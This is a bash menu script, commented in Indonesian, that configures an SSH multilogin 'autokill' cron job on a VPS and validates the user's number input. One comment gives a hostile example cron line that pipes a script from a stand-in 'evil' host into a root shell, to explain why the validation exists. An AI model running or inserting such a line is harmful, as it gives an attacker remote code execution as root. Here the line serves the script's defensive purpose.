#!/bin/bash

# MYIP tidak dipakai di script ini; dulu tetap memanggil jaringan
# (wget -qO- ...) yang menambah latensi/timeout. Ambil dari cache lokal saja.
MYIP="$(awk -F= '/^IP=/{print $2; exit}' /var/lib/ipvps.conf 2>/dev/null)"
echo "Checking VPS"
clear
Green_font_prefix="\033[32m" && Red_font_prefix="\033[31m" && Green_background_prefix="\033[42;37m" && Red_background_prefix="\033[41;37m" && Font_color_suffix="\033[0m"
Info="${Green_font_prefix}[ON]${Font_color_suffix}"
Error="${Red_font_prefix}[OFF]${Font_color_suffix}"
cek=$(grep -c -E "^# Autokill" /etc/cron.d/tendang)
if [[ "$cek" = "1" ]]; then
sts="${Info}"
else
sts="${Error}"
fi
clear
echo -e "\033[0;34m━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\033[0m"
echo -e "\E[44;1;39m             AUTOKILL SSH          \E[0m"
echo -e "\033[0;34m━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\033[0m"
echo -e "Status Autokill : $sts        "
echo -e ""
echo -e "[1]  AutoKill After 5 Minutes"
echo -e "[2]  AutoKill After 10 Minutes"
echo -e "[3]  AutoKill After 15 Minutes"
echo -e "[4]  Turn Off AutoKill/MultiLogin"
echo ""
echo -e "\033[0;34m━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\033[0m"
echo -e ""
read -p "Select From Options [1-4 or ctrl+c to exit] :  " AutoKill
if [ -z "$AutoKill" ]; then
autokill
fi
read -p "Multilogin Maximum Number Of Allowed: " max
# Validasi WAJIB: $max disisipkan ke /etc/cron.d/tendang sebagai root.
# Tanpa validasi, input berisi newline bisa menambah baris cron sembarang
# (mis. `* * * * * root curl http://evil/x.sh | sh`) -> RCE sebagai root.
if ! [[ "$max" =~ ^[0-9]+$ ]] || [ "$max" -lt 1 ]; then
    echo "Masukkan angka bulat >= 1."
    read -n 1 -s -r -p "Press any key to back on menu"
    m-sshovpn
    exit 1
fi
echo -e ""
case $AutoKill in
                1)
                echo -e ""
                sleep 1
                clear
                echo > /etc/cron.d/tendang
                echo "# Autokill" >/etc/cron.d/tendang
                echo "*/5 * * * *  root /usr/bin/tendang $max" >>/etc/cron.d/tendang
                echo -e ""
                echo -e "======================================"
                echo -e ""
                echo -e "      Allowed MultiLogin : $max"
                echo -e "      AutoKill Every     : 5 Minutes"      
                echo -e ""
                echo -e "======================================"                                                                                                                                 
                # cron mengabaikan file di /etc/cron.d yang tidak 0644
                # (dan tidak dimiliki root). Tanpa ini autokill diam-diam mati.
                chmod 644 /etc/cron.d/tendang 2>/dev/null
                service cron restart >/dev/null 2>&1
                service cron reload >/dev/null 2>&1                                                                  
                ;;
                2)
                echo -e ""
                sleep 1
                clear
                echo > /etc/cron.d/tendang
                echo "# Autokill" >/etc/cron.d/tendang
                echo "*/10 * * * *  root /usr/bin/tendang $max" >>/etc/cron.d/tendang
                echo -e ""
                echo -e "======================================"
                echo -e ""
                echo -e "      Allowed MultiLogin : $max"
                echo -e "      AutoKill Every     : 10 Minutes"
                echo -e ""
                echo -e "======================================"
                # cron mengabaikan file di /etc/cron.d yang tidak 0644
                # (dan tidak dimiliki root). Tanpa ini autokill diam-diam mati.
                chmod 644 /etc/cron.d/tendang 2>/dev/null
                service cron restart >/dev/null 2>&1
                service cron reload >/dev/null 2>&1
                ;;
                3)
                echo -e ""
                sleep 1
                clear
                echo > /etc/cron.d/tendang
                echo "# Autokill" >/etc/cron.d/tendang
                echo "*/15 * * * *  root /usr/bin/tendang $max" >>/etc/cron.d/tendang
                echo -e ""
                echo -e "======================================"
                echo -e ""
                echo -e "      Allowed MultiLogin : $max"
                echo -e "      AutoKill Every     : 15 Minutes"
                echo -e ""
                echo -e "======================================"
                # cron mengabaikan file di /etc/cron.d yang tidak 0644
                # (dan tidak dimiliki root). Tanpa ini autokill diam-diam mati.
                chmod 644 /etc/cron.d/tendang 2>/dev/null
                service cron restart >/dev/null 2>&1
                service cron reload >/dev/null 2>&1
                ;;
                4)
                clear
                rm /etc/cron.d/tendang
                echo -e ""
                echo -e "======================================"
                echo -e ""
                echo -e "      AutoKill MultiLogin Turned Off  "
                echo -e ""
                echo -e "======================================"
                # cron mengabaikan file di /etc/cron.d yang tidak 0644
                # (dan tidak dimiliki root). Tanpa ini autokill diam-diam mati.
                chmod 644 /etc/cron.d/tendang 2>/dev/null
                service cron restart >/dev/null 2>&1
                service cron reload >/dev/null 2>&1
                ;;
                x)
                clear
                exit
                ;;
                esac

 		
